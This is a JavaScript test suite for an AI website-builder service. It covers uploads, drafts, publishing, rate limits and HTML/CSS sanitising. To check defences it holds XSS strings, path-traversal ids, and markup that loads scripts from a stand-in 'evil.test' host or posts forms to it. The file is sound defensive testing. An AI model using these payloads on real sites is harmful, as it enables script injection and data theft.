import test from 'node:test';
import assert from 'node:assert/strict';
import { createBarHandler, createMediaHandler, createSiteHandler, createLimiter, imageType, MAX_SITES, MAX_DRAFTS, MAX_MEDIA } from '../lib/bar-server.js';
import { cleanCss, renderSite, normalizeSpec, cleanSlug, slugProblem, parseReply, pickTemplate, templateKey, TEMPLATES, bindImages, fallbackSpec } from '../lib/bar.js';

const memory = () => {
  const m = new Map(), bin = new Map();
  return {
    m, bin,
    get: async p => (m.has(p) ? structuredClone(m.get(p)) : null), put: async (p, v) => { m.set(p, structuredClone(v)); },
    del: async p => { m.delete(p); bin.delete(p); }, list: async pre => [...m.keys()].filter(k => k.startsWith(pre)),
    getBinary: async p => bin.get(p) ?? null, putBinary: async (p, bytes, type) => { bin.set(p, { bytes, type }); },
  };
};
const tokens = { tokA: 'alice', tokB: 'bob', tokNone: '' };
const whoami = async t => (t in tokens ? { username: tokens[t] } : null);
const call = (h, body, origin) => h(new Request('https://auroraprime.co.ke/api/bar', { method: 'POST', headers: origin ? { origin } : {}, body: JSON.stringify(body) })).then(async r => ({ status: r.status, ...(await r.json()) }));
const good = JSON.stringify({ note: 'Built.', accent: 'emerald', title: 'Mandazi Hut', hero: { headline: 'Fresh daily', image: 'img1', cta: { label: 'Order', href: 'tel:+254700000000' } }, sections: [{ kind: 'cards', title: 'Menu', items: [{ title: 'Mandazi', text: 'Hot' }] }], contact: { email: 'hi@example.com' } });
const make = (extra = {}) => { const store = memory(); const seen = []; return { store, seen, h: createBarHandler({ store, whoami, generate: async a => { seen.push(a); return good; }, limiter: createLimiter(), ...extra }) }; };
// a tiny but real-looking JPEG/PNG header is enough: the server looks at the first bytes
const jpeg = Buffer.concat([Buffer.from([0xff, 0xd8, 0xff, 0xe0, 0, 16, 0x4a, 0x46, 0x49, 0x46, 0, 1, 1, 0]), Buffer.alloc(200, 7)]).toString('base64');
const exe = Buffer.concat([Buffer.from('MZ'), Buffer.alloc(100)]).toString('base64');
const upload = (h, token = 'tokA', data = jpeg) => call(h, { action: 'upload', token, data });

test('slug rules', () => {
  assert.equal(cleanSlug('  My Cool Site! '), 'my-cool-site');
  assert.ok(slugProblem('journey')); assert.ok(slugProblem('ab')); assert.ok(slugProblem('a--b')); assert.ok(slugProblem('-abc'));
  assert.equal(slugProblem('mandazi-hut'), '');
});

test('eight templates, old names still work, auto avoids the last one', () => {
  assert.equal(Object.keys(TEMPLATES).length, 8);
  assert.equal(templateKey('business'), 'forest'); assert.equal(templateKey('nope'), '');
  const seen = new Set();
  for (let i = 0; i < 200; i++) { const t = pickTemplate(['aurora']); assert.notEqual(t, 'aurora'); seen.add(t); }
  assert.equal(seen.size, 7, 'every other template comes up');
});

test('spec is sanitised: no HTML, no script links, only known photo ids', () => {
  const id = 'a'.repeat(20);
  const html = renderSite(normalizeSpec({ title: '<img src=x onerror=alert(1)>', images: [{ id, alt: '"><b>' }, { id: '../../etc/passwd', alt: 'x' }], hero: { image: id, headline: '"><script>x</script>', cta: { label: 'go', href: 'javascript:alert(1)' } }, sections: [{ kind: 'gallery', title: 'G', items: [{ image: id, title: 'c' }, { image: 'f'.repeat(20), title: 'ghost' }] }, { kind: 'cards', title: 'S', items: [{ title: '<b>', text: 'a&b' }] }], contact: { email: 'a@b.co' } }), 'demo');
  assert.ok(!/<img src=x|<script>x|javascript:|etc\/passwd/i.test(html));
  const bare = html.replace(/"[^"]*"/g, '""');
  assert.ok(!/<[a-z][^>]*\s(on[a-z]+|style)=/i.test(bare), 'no inline handlers or styles on any tag');
  assert.equal((html.match(/<script/g) || []).length, 2, 'only the shared site.js and guide.js');
  assert.ok(html.includes(`/api/media?id=${id}`) && !html.includes('f'.repeat(20)), 'unknown photo ids are dropped');
  assert.ok(html.includes('support@auroraprime.co.ke') && html.includes('254731957736'));
});

test('every template renders a full page', () => {
  for (const key of Object.keys(TEMPLATES)) {
    const html = renderSite(fallbackSpec('A bakery in Kenya. Fresh mandazi daily.', key), 'x');
    assert.match(html, new RegExp(`data-t="${key}"`)); assert.ok(html.length > 1500, key);
  }
});

test('photos are placed: AI names them img1.., unplaced ones still get used', () => {
  const ids = ['a'.repeat(20), 'b'.repeat(20), 'c'.repeat(20)];
  const list = ids.map((id, i) => ({ id, alt: `photo ${i}` }));
  const n = normalizeSpec(bindImages({ title: 'T', hero: { headline: 'H', image: 'img2' }, sections: [{ kind: 'cards', title: 'x', items: [{ title: 'a' }] }] }, list));
  assert.equal(n.hero.image, ids[1]);
  const gal = n.sections.at(-1); assert.equal(gal.kind, 'gallery'); assert.deepEqual(gal.items.map(i => i.image).sort(), [ids[0], ids[2]].sort());
  assert.equal(normalizeSpec(bindImages({ title: 'T', hero: { headline: 'H', image: 'img9' } }, [])).hero.image, '');
});

test('parseReply copes with fences and chatter', () => {
  assert.deepEqual(parseReply('Sure!\n```json\n{"a":1}\n```'), { a: 1 });
  assert.equal(parseReply('no json'), null);
});

test('uploads: only real pictures, only yours, capped, and served with the right type', async () => {
  const { h, store } = make();
  assert.equal((await upload(h, 'nope')).status, 401);
  assert.equal((await upload(h, 'tokA', exe)).status, 415, 'not a picture');
  assert.equal((await upload(h, 'tokA', '!!!not base64')).status, 400);
  assert.equal((await call(h, { action: 'upload', token: 'tokA', data: Buffer.alloc(1_600_000, 1).toString('base64') })).status, 413);
  const ok = await upload(h);
  assert.equal(ok.status, 200); assert.match(ok.id, /^[a-f0-9]{20}$/);
  const media = createMediaHandler({ store });
  const res = await media(new Request(`https://x/api/media?id=${ok.id}`));
  assert.equal(res.status, 200); assert.equal(res.headers.get('content-type'), 'image/jpeg');
  assert.match(res.headers.get('content-security-policy'), /sandbox/); assert.equal(res.headers.get('x-content-type-options'), 'nosniff');
  assert.equal((await media(new Request('https://x/api/media?id=' + 'e'.repeat(20)))).status, 404);
  assert.equal((await media(new Request('https://x/api/media?id=../secret'))).status, 404);
  assert.equal((await call(h, { action: 'media-delete', token: 'tokB', id: ok.id })).status, 404, 'not bob\'s');
  assert.equal((await call(h, { action: 'media-delete', token: 'tokA', id: ok.id })).status, 200);
  assert.equal((await media(new Request(`https://x/api/media?id=${ok.id}`))).status, 404);
  assert.equal(imageType(new Uint8Array(20)), '');
  const cap = make({ uploadLimiter: createLimiter({ perMinute: 999, perDay: 999 }) });
  for (let i = 0; i < MAX_MEDIA; i++) assert.equal((await upload(cap.h)).status, 200);
  assert.equal((await upload(cap.h)).status, 403);
});

test('generate: sign-in, template per build, photos reach the brain, falls back when the AI fails', async () => {
  const { h, seen } = make();
  assert.equal((await call(h, { action: 'generate', mode: 'template', token: 'nope', prompt: 'x' })).status, 401);
  const pic = await upload(h);
  const a = await call(h, { action: 'generate', mode: 'template', token: 'tokA', prompt: 'bakery', template: 'auto', avoid: ['aurora', 'forest'], images: [{ id: pic.id, alt: 'a tray of mandazi' }] });
  assert.equal(a.status, 200); assert.equal(a.source, 'aurora'); assert.equal(a.spec.title, 'Mandazi Hut');
  assert.ok(!['aurora', 'forest'].includes(a.template), 'auto avoided the templates it was told to');
  assert.equal(a.spec.hero.image, pic.id); assert.equal(a.spec.images[0].alt, 'a tray of mandazi');
  assert.equal(seen[0].images.length, 1); assert.equal(seen[0].images[0].type, 'image/jpeg');
  assert.match(seen[0].prompt, /img1 = "a tray of mandazi"/);
  const other = await call(h, { action: 'generate', mode: 'template', token: 'tokB', prompt: 'x', images: [{ id: pic.id, alt: 'stolen' }] });
  assert.equal(other.spec.images.length, 0, 'cannot use someone else\'s picture');
  const fixed = await call(h, { action: 'generate', mode: 'template', token: 'tokA', prompt: 'x', template: 'poster' });
  assert.equal(fixed.template, 'poster');
  const tweak = await call(h, { action: 'generate', mode: 'template', token: 'tokA', prompt: 'x', previous: fixed.spec, instruction: 'make it louder', template: 'auto' });
  assert.equal(tweak.template, 'poster', 'a change request keeps its template');
  const down = createBarHandler({ store: memory(), whoami, generate: async () => { throw new Error('down'); } });
  const fb = await call(down, { action: 'generate', mode: 'template', token: 'tokA', prompt: 'A bakery in Kenya. Fresh mandazi.', template: 'forest' });
  assert.equal(fb.source, 'template'); assert.ok(fb.spec.sections.length); assert.equal(fb.template, 'forest');
  const junk = createBarHandler({ store: memory(), whoami, generate: async () => 'I cannot do that' });
  assert.equal((await call(junk, { action: 'generate', mode: 'template', token: 'tokA', prompt: 'x' })).source, 'template');
});

test('a person without a Primegram username is refused', async () => {
  const { h } = make();
  assert.equal((await call(h, { action: 'generate', mode: 'template', token: 'tokNone', prompt: 'x' })).status, 401);
});

test('drafts: saved per person, capped, loadable and deletable', async () => {
  const { h } = make();
  const spec = (await call(h, { action: 'generate', mode: 'template', token: 'tokA', prompt: 'bakery' })).spec;
  assert.equal((await call(h, { action: 'draft-save', token: 'nope', spec })).status, 401);
  const saved = await call(h, { action: 'draft-save', token: 'tokA', spec, prompt: 'bakery' });
  assert.equal(saved.status, 200); assert.match(saved.id, /^[a-f0-9]{12}$/);
  const again = await call(h, { action: 'draft-save', token: 'tokA', id: saved.id, spec: { ...spec, title: 'Renamed' }, prompt: 'bakery' });
  assert.equal(again.id, saved.id, 'saving again updates the same draft');
  const list = await call(h, { action: 'drafts', token: 'tokA' });
  assert.equal(list.drafts.length, 1); assert.equal(list.drafts[0].name, 'Renamed');
  assert.equal((await call(h, { action: 'drafts', token: 'tokB' })).drafts.length, 0);
  assert.equal((await call(h, { action: 'draft-load', token: 'tokB', id: saved.id })).status, 404);
  assert.equal((await call(h, { action: 'draft-load', token: 'tokA', id: saved.id })).prompt, 'bakery');
  for (let i = 1; i < MAX_DRAFTS; i++) assert.equal((await call(h, { action: 'draft-save', token: 'tokA', spec })).status, 200);
  assert.equal((await call(h, { action: 'draft-save', token: 'tokA', spec })).status, 403);
  assert.equal((await call(h, { action: 'draft-delete', token: 'tokA', id: saved.id })).status, 200);
  assert.equal((await call(h, { action: 'draft-save', token: 'tokA', spec })).status, 200);
});

test('publish: ownership, limits, reserved names, directory, photos must be yours', async () => {
  const { h, store } = make();
  const pic = await upload(h);
  const spec = (await call(h, { action: 'generate', mode: 'template', token: 'tokA', prompt: 'bakery', images: [{ id: pic.id, alt: 'x' }] })).spec;
  const pub = (token, slug, extra = {}) => call(h, { action: 'publish', token, slug, spec, ...extra });
  assert.equal((await pub('nope', 'mandazi')).status, 401);
  assert.equal((await pub('tokA', 'journey')).status, 400);
  const first = await pub('tokA', 'mandazi-hut');
  assert.equal(first.status, 200); assert.equal(first.url, 'https://auroraprime.co.ke/mandazi-hut');
  assert.equal((await pub('tokB', 'mandazi-hut')).status, 409, 'someone else cannot take it');
  assert.equal((await pub('tokA', 'mandazi-hut')).status, 200, 'owner can update');
  const stolen = await call(h, { action: 'publish', token: 'tokB', slug: 'bobs-site', spec });
  assert.equal(stolen.status, 200); assert.equal((await store.get('sites/bobs-site.json')).spec.images.length, 0, 'bob cannot publish alice\'s picture');
  for (let i = 2; i <= MAX_SITES; i++) assert.equal((await pub('tokA', `site-${i}`)).status, 200);
  assert.equal((await pub('tokA', 'one-too-many')).status, 403);
  assert.equal((await call(h, { action: 'mine', token: 'tokA' })).sites.length, MAX_SITES);
  assert.equal((await call(h, { action: 'check', slug: 'mandazi-hut' })).ok, false);
  assert.equal((await call(h, { action: 'check', slug: 'free-name' })).ok, true);
  assert.equal((await call(h, { action: 'remove', token: 'tokB', slug: 'mandazi-hut' })).status, 404);
  assert.equal((await call(h, { action: 'remove', token: 'tokA', slug: 'mandazi-hut' })).status, 200);
  assert.equal(await store.get('sites/mandazi-hut.json'), null);
  assert.equal(await store.get('directory/mandazi-hut.json'), null);
});

test('directory: public search of live sites, unlisted ones stay out', async () => {
  const { h } = make();
  const bakery = (await call(h, { action: 'generate', mode: 'template', token: 'tokA', prompt: 'bakery' })).spec;
  const garage = { ...bakery, title: 'Nairobi Garage', tagline: 'Cars fixed fast' };
  await call(h, { action: 'publish', token: 'tokA', slug: 'mandazi-hut', spec: bakery });
  await call(h, { action: 'publish', token: 'tokB', slug: 'city-garage', spec: garage });
  await call(h, { action: 'publish', token: 'tokB', slug: 'secret-shop', spec: { ...garage, title: 'Secret' }, listed: false });
  const all = await call(h, { action: 'directory' });
  assert.deepEqual(all.sites.map(s => s.slug).sort(), ['city-garage', 'mandazi-hut']);
  assert.equal((await call(h, { action: 'directory', q: 'cars' })).sites[0].slug, 'city-garage');
  assert.equal((await call(h, { action: 'directory', q: 'zzz' })).sites.length, 0);
  assert.equal((await call(h, { action: 'directory', q: 'x'.repeat(500) })).status, 200);
});

test('limits and origins', async () => {
  const { h } = make({ limiter: createLimiter({ perMinute: 2 }) });
  const g = () => call(h, { action: 'generate', mode: 'template', token: 'tokA', prompt: 'x' });
  assert.equal((await g()).status, 200); assert.equal((await g()).status, 200); assert.equal((await g()).status, 429);
  assert.equal((await call(h, { action: 'check', slug: 'abc' }, 'https://evil.example')).status, 403);
  assert.equal((await call(h, { action: 'check', slug: 'abcd' }, 'https://auroraprime.co.ke')).status, 200);
  assert.equal((await h(new Request('https://x/api/bar', { method: 'POST', body: JSON.stringify({ action: 'check', slug: 'abcd', pad: 'x'.repeat(60000) }) }))).status, 413);
  assert.equal((await h(new Request('https://x/api/bar', { method: 'POST', body: 'x'.repeat(2_400_000) }))).status, 413);
  assert.equal((await h(new Request('https://x/api/bar'))).status, 405);
});

test('serving a hosted site', async () => {
  const { h, store } = make();
  const spec = (await call(h, { action: 'generate', mode: 'template', token: 'tokA', prompt: 'bakery' })).spec;
  await call(h, { action: 'publish', token: 'tokA', slug: 'mandazi-hut', spec });
  const site = createSiteHandler({ store });
  const get = q => site(new Request(`https://auroraprime.co.ke/api/site?${q}`));
  const ok = await get('slug=mandazi-hut');
  assert.equal(ok.status, 200);
  assert.match(ok.headers.get('content-security-policy'), /script-src 'self'/);
  assert.match(ok.headers.get('content-security-policy'), /img-src 'self' data:/);
  assert.match(await ok.text(), /Mandazi Hut/);
  assert.equal((await get('slug=nobody-here')).status, 404);
  const folder = await get('slug=journey');
  assert.equal(folder.status, 308); assert.equal(folder.headers.get('location'), '/journey/');
  assert.equal((await get('slug=journey&s=1')).status, 404, 'no redirect loop');
  assert.equal((await get('slug=..%2Fsecret')).status, 404);
  assert.equal((await site(new Request('https://x/api/site?slug=abc', { method: 'POST' }))).status, 405);
});

test('design code: effects are whitelisted and the stylesheet is cleaned', () => {
  const nasty = '.hero{background:url(https://evil.test/x.png)} .hero h1{color:red} #aurora-ai{display:none} .ai-fab{opacity:0} .x{position:fixed;top:0} @import "https://evil.test/a.css"; @media (max-width:600px){.sub{font-size:1rem}} body{behavior:url(x)}';
  const css = cleanCss(nasty);
  assert.ok(css.includes('.hero h1{color:red}') && css.includes('@media (max-width:600px)'));
  for (const bad of ['url(', 'evil', 'aurora-ai', 'ai-fab', 'fixed', '@import', 'behavior']) assert.ok(!css.includes(bad), bad);
  assert.ok(css.includes('position:absolute'));
  assert.ok(cleanCss('a{b:c}'.repeat(2000)).length <= 3000);
  const spec = normalizeSpec({ code: { fx: ['tilt', 'evil', 'tilt', 'count'], css: '.hero{outline:1px solid red}' } }, 'neon');
  assert.deepEqual(spec.code.fx, ['tilt', 'count']);
  assert.equal(normalizeSpec({}, 'neon').code.css, '');
  assert.ok(fallbackSpec('A garage', 'neon').code.fx.includes('tilt'));
});

test('a site with design code is served with a hash for that one stylesheet only', async () => {
  const store = memory();
  const spec = normalizeSpec({ title: 'Glow', code: { fx: ['spotlight'], css: '.hero h1{text-shadow:0 0 20px gold}' } }, 'neon');
  await store.put('sites/glow-co.json', { spec });
  await store.put('sites/plain-co.json', { spec: normalizeSpec({ title: 'Plain' }, 'neon') });
  const site = createSiteHandler({ store });
  const get = slug => site(new Request(`https://auroraprime.co.ke/api/site?slug=${slug}`));
  const a = await get('glow-co'), html = await a.text(), csp = a.headers.get('content-security-policy');
  assert.match(html, /<style data-aurora-code>\.hero h1\{text-shadow:0 0 20px gold\}<\/style>/);
  assert.match(html, /data-fx="spotlight"/);
  assert.match(csp, /style-src 'self' 'sha256-[A-Za-z0-9+/=]+'/);
  const b = await get('plain-co');
  assert.ok(!/sha256/.test(b.headers.get('content-security-policy')));
});

test('the word Kisii is gone from the site pages', async () => {
  const { readFileSync } = await import('node:fs');
  for (const f of ['index.html', 'store.html', 'bar/index.html', 'lib/bar.js', 'motion.html']) assert.ok(!/kisii/i.test(readFileSync(new URL('../' + f, import.meta.url), 'utf8')), f);
});

test('Aurora reads a request instead of repeating it', async () => {
  const { understand } = await import('../lib/bar.js');
  const u = understand('build me a samosa selling website');
  assert.equal(u.kind, 'food'); assert.equal(u.subject, 'samosa'); assert.equal(u.name, 'Samosa Corner');
  const spec = fallbackSpec('build me a samosa selling website', 'sunset');
  const all = JSON.stringify(spec).toLowerCase();
  for (const echo of ['build me', 'selling website']) assert.ok(!all.includes(echo), echo);
  assert.match(spec.hero.headline, /samosas/i);
  assert.equal(understand('I want a site for my salon called Glow Beauty').name, 'Glow Beauty');
  // the AI is told how the request was read, and told not to copy it
  const { brainMessages, AURORA_BRAIN } = await import('../lib/bar.js');
  assert.match(brainMessages({ prompt: 'samosa shop', template: 'neon' }), /food business or idea about "samosa"/);
  assert.match(AURORA_BRAIN, /UNDERSTAND FIRST/);
});

test('tap to edit: only known text paths change, photo positions are kept and drawn', async () => {
  const { setPath, setImagePos, EDIT_PATH } = await import('../lib/bar.js');
  const id = 'a'.repeat(20);
  let spec = normalizeSpec({ title: 'Hut', hero: { headline: 'Old', image: id }, images: [{ id, alt: 'x' }], sections: [{ kind: 'cards', title: 'Menu', items: [{ title: 'A', text: 'b' }] }] }, 'neon');
  assert.equal(setPath(spec, 'hero.headline', 'New').hero.headline, 'New');
  assert.equal(setPath(spec, 'sections.0.items.0.text', 'Fresh').sections[0].items[0].text, 'Fresh');
  for (const bad of ['__proto__.x', 'hero.image', 'images.0.id', 'code.css', 'sections.9.title', 'hero.cta.href']) assert.equal(setPath(spec, bad, 'x'), null, bad);
  assert.ok(!EDIT_PATH.test('code.css'));
  assert.equal(setImagePos(spec, 'b'.repeat(20), 1, 1), null);
  spec = setImagePos(spec, id, 130, -5);
  assert.deepEqual(normalizeSpec(spec).images[0].pos, { x: 100, y: 0 });
  assert.match(renderSite(spec), new RegExp(`\\.p-${id}\\{object-position:100% 0%\\}`));
  assert.ok(!renderSite(spec).includes('data-e='));
  assert.ok(!renderSite(spec).includes('edit.js'));
  const edit = renderSite(spec, '', { edit: true });
  assert.match(edit, /data-e="hero.headline"/); assert.match(edit, /data-img=/); assert.match(edit, /src="\/bar\/edit.js"/);
});

test('a moved photo keeps its position through a change request, a save and the hosted page', async () => {
  const { store, h } = make();
  const up = await upload(h); const id = up.id;
  const pos = { x: 20, y: 80 };
  const spec = normalizeSpec({ title: 'Hut', images: [{ id, alt: 'tray', pos }], hero: { headline: 'Hi', image: id } }, 'neon');
  const tweak = await call(h, { action: 'generate', mode: 'template', token: 'tokA', prompt: 'x', instruction: 'shorter', previous: spec, images: [{ id, alt: 'tray' }] });
  assert.deepEqual(tweak.spec.images[0].pos, pos);
  const saved = await call(h, { action: 'draft-save', token: 'tokA', spec, prompt: 'x' });
  assert.equal(saved.status, 200);
  const draft = (await call(h, { action: 'draft-load', token: 'tokA', id: saved.id }));
  assert.deepEqual((draft.spec ?? draft.draft?.spec).images[0].pos, pos);
  assert.equal((await call(h, { action: 'publish', token: 'tokA', slug: 'tray-hut', spec })).status, 200);
  const res = await createSiteHandler({ store })(new Request('https://auroraprime.co.ke/api/site?slug=tray-hut'));
  assert.match(await res.text(), /object-position:20% 80%/);
  assert.match(res.headers.get('content-security-policy'), /sha256-/);
});

// ---------------------------------------------------------------- Aura Code (real HTML sites)
const CODE_REPLY = (extra = '') => `NOTE: I built a one-page site for your samosa shop. Next, ask me to add prices.
---HTML---
<!doctype html><html lang="en"><head><meta charset="utf-8"><title>Samosa Corner</title><meta name="description" content="Hot samosas"></head>
<body id="top"><header><nav><a href="#menu">Menu</a><a href="#missing">Broken</a><a href="#">Dead</a></nav></header>
<main><section id="menu"><h1>Hot samosas</h1><img src="{{img1}}" alt="tray"><button class="order">Order</button><button>Nothing</button></section><section id="contact"><h2>Contact</h2></section></main>
<script>document.querySelector('.order').addEventListener('click',function(){location.hash='#contact'});</script>${extra}</body></html>`;

test('Aura Code writes real HTML, checks every button and link, and uses the photo', async () => {
  const seen = [];
  const { h } = make({ generate: async a => { seen.push(a); return CODE_REPLY(); } });
  const up = await upload(h);
  const out = await call(h, { action: 'generate', token: 'tokA', prompt: 'build me a samosa selling website', images: [{ id: up.id, alt: 'tray' }], contact: { whatsapp: '+254700000000' } });
  assert.equal(out.status, 200); assert.equal(out.mode, 'code'); assert.equal(out.source, 'aurora');
  assert.match(out.note, /samosa shop/i);
  assert.ok(out.html.includes(`/api/media?id=${up.id}`), 'the photo is in the site');
  assert.ok(!out.html.includes('{{img1}}'));
  assert.ok(out.check.fixed.length >= 3, 'missing target, dead link and dead button were repaired');
  assert.equal(out.check.ok, true); assert.equal(out.check.left.length, 0);
  assert.equal(seen[0].kind, 'code'); assert.match(seen[0].prompt, /254700000000/); assert.match(seen[0].prompt, /food business/);
  assert.match(seen[0].system, /UNDERSTAND FIRST/); assert.equal(seen[0].images.length, 1);
});

test('Aura Code never builds from a template unless asked, and falls back to its own code when the AI fails', async () => {
  const { h } = make({ generate: async () => { throw Object.assign(new Error('quota'), { status: 429, say: "You've used today's Aurora AI questions." }); } });
  const out = await call(h, { action: 'generate', token: 'tokA', prompt: 'build me a samosa selling website' });
  assert.equal(out.mode, 'code'); assert.equal(out.source, 'template'); assert.equal(out.why, 'quota');
  assert.ok(out.html.startsWith('<!doctype html>')); assert.match(out.html, /Samosa Corner/); assert.ok(!/build me a/i.test(out.html));
  assert.equal(out.check.ok, true);
  assert.match(out.note, /no questions left/i);
  const cut = make({ generate: async () => '<!doctype html><html><body>' + 'x'.repeat(300) }); // cut off, no closing tags
  assert.equal((await call(cut.h, { action: 'generate', token: 'tokA', prompt: 'a gym' })).why, 'cut');
});

test('Aura Code: changing a site keeps it when the AI is away; signing in is required', async () => {
  const { h } = make({ generate: async () => { throw new Error('down'); } });
  const prev = '<!doctype html><html><head><title>Mine</title></head><body><h1 id="a">Mine</h1><p>' + 'hello '.repeat(60) + '</p></body></html>';
  const out = await call(h, { action: 'generate', token: 'tokA', prompt: 'x', html: prev, instruction: 'shorter' });
  assert.ok(out.html.includes('Mine') && out.source === 'template'); assert.match(out.note, /Nothing was lost/);
  assert.equal((await call(h, { action: 'generate', token: 'nope', prompt: 'x' })).status, 401);
  assert.equal((await call(h, { action: 'publish', mode: 'code', token: 'nope', slug: 'abc-shop', html: prev })).status, 401);
});

test('Aura Code sites are saved as drafts, published, listed, and served in a sandbox with no access to the main site', async () => {
  const { h, store } = make({ generate: async () => CODE_REPLY() });
  const up = await upload(h);
  const built = await call(h, { action: 'generate', token: 'tokA', prompt: 'samosas', images: [{ id: up.id, alt: 'tray' }] });
  const saved = await call(h, { action: 'draft-save', token: 'tokA', mode: 'code', html: built.html, prompt: 'samosas' });
  assert.equal(saved.status, 200);
  assert.equal((await call(h, { action: 'drafts', token: 'tokA' })).drafts[0].template, 'code');
  const loaded = await call(h, { action: 'draft-load', token: 'tokA', id: saved.id });
  assert.equal(loaded.mode, 'code'); assert.equal(loaded.html, built.html);
  // someone else's photo cannot be hot-linked into a site
  const stolen = built.html.replace(up.id, 'c'.repeat(20));
  const pub = await call(h, { action: 'publish', token: 'tokB', mode: 'code', slug: 'samosa-corner', html: stolen });
  assert.equal(pub.status, 200); assert.equal(pub.check.ok, true);
  assert.ok(!(await store.get('sites/samosa-corner.json')).html.includes('c'.repeat(20)));
  const mine = await call(h, { action: 'publish', token: 'tokA', mode: 'code', slug: 'tray-samosas', html: built.html });
  assert.equal(mine.status, 200);
  assert.equal((await call(h, { action: 'directory', q: 'samosa' })).sites.length, 2);
  assert.equal((await call(h, { action: 'load', token: 'tokA', slug: 'tray-samosas' })).mode, 'code');
  const res = await createSiteHandler({ store })(new Request('https://auroraprime.co.ke/api/site?slug=tray-samosas'));
  const page = await res.text(), csp = res.headers.get('content-security-policy');
  assert.equal(res.status, 200); assert.match(csp, /^sandbox allow-scripts/); assert.ok(!/allow-same-origin/.test(csp));
  assert.match(csp, /connect-src 'none'/); assert.match(csp, /form-action 'none'/);
  assert.match(page, /bar\/guide\.js/); assert.match(page, /<h1>Hot samosas<\/h1>/);
  assert.match(page, new RegExp(`/api/media\\?id=${up.id}`));
});

test('code cleaning removes what the sandbox would block anyway', async () => {
  const { cleanHtml, lintCode } = await import('../lib/code.js');
  const dirty = '<html><head><script src="https://evil.test/x.js"></script><link rel="stylesheet" href="https://evil.test/a.css"><meta http-equiv="refresh" content="0;url=https://evil.test"><base href="https://evil.test/"></head><body><iframe src="https://evil.test"></iframe><form action="https://evil.test/steal" method="post"><button>Go</button></form><a href="javascript:alert(1)">x</a></body></html>';
  const clean = cleanHtml(dirty);
  for (const bad of ['evil.test', 'iframe', '<base', 'javascript:', 'refresh']) assert.ok(!clean.includes(bad), bad);
  assert.match(clean, /^<!doctype html>/); assert.match(clean, /viewport/);
  assert.ok(lintCode('<a href="https://wa.me/254700000000">WhatsApp</a><a href="mailto:a@b.co">Mail</a><a href="tel:+254700000000">Call</a>').problems.length === 0);
  assert.equal(lintCode('<a href="http://insecure.test">x</a>').problems[0].type, 'bad-link');
});

test('Aura Code allowance: 6 prompts and 2 new sites a day, tokens counted, resets at Kenyan midnight', async () => {
  const { dayKey, nextMidnight, LIMITS } = await import('../lib/usage.js');
  assert.deepEqual(LIMITS, { prompts: 6, sites: 2 });
  assert.equal(dayKey(Date.parse('2026-12-06T20:59:00Z')), '2026-12-06'); // 23:59 in Kenya
  assert.equal(dayKey(Date.parse('2026-12-06T21:00:00Z')), '2026-12-07'); // midnight in Kenya
  assert.equal(nextMidnight(Date.parse('2026-12-06T12:00:00Z')), '2026-12-06T21:00:00.000Z');
  const { h } = make({ generate: async () => CODE_REPLY(), limiter: createLimiter({ perMinute: 100, perDay: 100 }) });
  const a = await call(h, { action: 'generate', token: 'tokA', prompt: 'a samosa shop website' });
  assert.equal(a.status, 200); assert.equal(a.usage.prompts, 1); assert.equal(a.usage.sites, 1); assert.ok(a.usage.tokens > 100);
  const b = await call(h, { action: 'generate', token: 'tokA', prompt: 'a garage website' });
  assert.equal(b.usage.sites, 2);
  const c = await call(h, { action: 'generate', token: 'tokA', prompt: 'a third website' });
  assert.equal(c.status, 429); assert.equal(c.limit, true); assert.match(c.error, /2 new sites/); assert.equal(c.usage.sitesLeft, 0);
  // changing an existing site still works, until the 6 prompts are used
  for (let i = 0; i < 4; i++) {
    const r = await call(h, { action: 'generate', token: 'tokA', prompt: 'a samosa shop website', html: a.html, instruction: 'make it bolder ' + i });
    assert.equal(r.status, 200, 'change ' + i); assert.equal(r.usage.sites, 2);
  }
  const last = await call(h, { action: 'generate', token: 'tokA', prompt: 'x', html: a.html, instruction: 'one more' });
  assert.equal(last.status, 429); assert.match(last.error, /6 Aura Code prompts/); assert.equal(last.usage.promptsLeft, 0);
  const u = await call(h, { action: 'usage', token: 'tokA' });
  assert.equal(u.usage.prompts, 6); assert.ok(u.usage.resetsAt);
  const other = await call(h, { action: 'usage', token: 'tokB' });
  assert.equal(other.usage.prompts, 0, 'allowance is per person');
  assert.equal((await call(h, { action: 'usage', token: 'tokNone' })).status, 401);
});
test('a prompt is not used up when the AI never answered', async () => {
  const { h } = make({ generate: async () => { throw new Error('down'); } });
  const a = await call(h, { action: 'generate', token: 'tokA', prompt: 'a bakery website' });
  assert.equal(a.status, 200); assert.equal(a.source, 'template'); assert.equal(a.usage.prompts, 0);
});
test('admin usage report: admins only, everyone listed with tokens, limits and a 7-day trend', async () => {
  const { h } = make({ generate: async () => CODE_REPLY(), admins: ['Alice'], limiter: createLimiter({ perMinute: 100, perDay: 100 }) });
  await call(h, { action: 'generate', token: 'tokA', prompt: 'a samosa shop' });
  await call(h, { action: 'generate', token: 'tokB', prompt: 'a garage' });
  await call(h, { action: 'generate', token: 'tokB', prompt: 'a salon' });
  const no = await call(h, { action: 'admin-usage', token: 'tokB' });
  assert.equal(no.status, 403); assert.equal(no.username, 'bob');
  assert.equal((await call(h, { action: 'admin-usage' })).status, 401);
  const r = await call(h, { action: 'admin-usage', token: 'tokA' });
  assert.equal(r.status, 200); assert.equal(r.rows.length, 2);
  assert.equal(r.rows[0].user, 'bob'); assert.equal(r.rows[0].prompts, 2); assert.equal(r.rows[0].log.length, 2);
  assert.equal(r.total.prompts, 3); assert.ok(r.total.tokens > 0); assert.equal(r.trend.length, 7); assert.equal(r.trend.at(-1).prompts, 3);
  const old = await call(h, { action: 'admin-usage', token: 'tokA', day: '2020-01-01' });
  assert.equal(old.rows.length, 0);
});
